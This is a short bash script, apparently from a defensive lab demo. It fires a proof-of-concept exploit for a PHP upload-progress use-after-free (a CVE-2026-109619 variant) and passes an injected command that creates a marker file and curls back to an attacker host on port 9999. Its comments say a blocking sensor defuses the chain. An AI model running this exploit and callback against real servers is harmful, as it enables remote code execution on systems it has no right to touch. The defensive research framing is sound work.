#!/bin/bash
# PHP2Shell RCE primitive — CVE-2026-109619 variant (inner
# current_file_bytes_processed zval stale-pointer).
# Fires Wiz's PoC619.py with a payload that WOULD drop /tmp/PWN_<tag> +
# call back to attacker:9999 if the forged zend_call_function actually
# dispatched.  On every binary we can legitimately obtain, it doesn't
# (see demo/README.md "Exploitation ceiling").
#
# The field-name mutation of php2shell_sensor --mode block prevents the
# vulnerable php_session_rfc1867_update() from running, so the forged
# chain is never reached.  Attacker-visible outcome is HTTP 200 in all
# defense modes (by design — silent defense).  Defender-side proof lives
# in the sensor log (write_ret=0 under block) and verify-109619.sh
# (DEFUSED verdict).  See attack-618-UAF.sh for the sister variant that
# targets CVE-2026-109618's outer post_bytes_processed zval.
#
# Run on ATTACKER.  Resolves PoC619.py relative to this script.
set -eu
HERE="$(cd "$(dirname "$0")" && pwd)"
TARGET_URL="${1:-http://192.0.2.5/webapp/upload.php}"
CALL_ADDR="${2:-0x7ffff66e9b90}"
ATTACKER_IP="${3:-192.0.2.4}"
TAG="rce$(date +%s)"   # alphanumeric only — PHP rejects underscores in SIDs

echo "[attack-619-UAF] firing PoC619 (upload-progress UAF)"
echo "[attack-619-UAF]   target: $TARGET_URL  tag=$TAG"

CMD="touch /tmp/PWN_${TAG}; curl --max-time 2 -s http://${ATTACKER_IP}:9999/${TAG} >/dev/null 2>&1"
python3 "${HERE}/PoC619.py" "$TARGET_URL" --call "$CALL_ADDR" --sid "$TAG" --command "$CMD" 2>&1 \
    | awk '/^status|^bytes|^command_in_body/{print "[attack-619-UAF]   "$0}'
echo "[attack-619-UAF] delivered.  Run verify.sh on target."
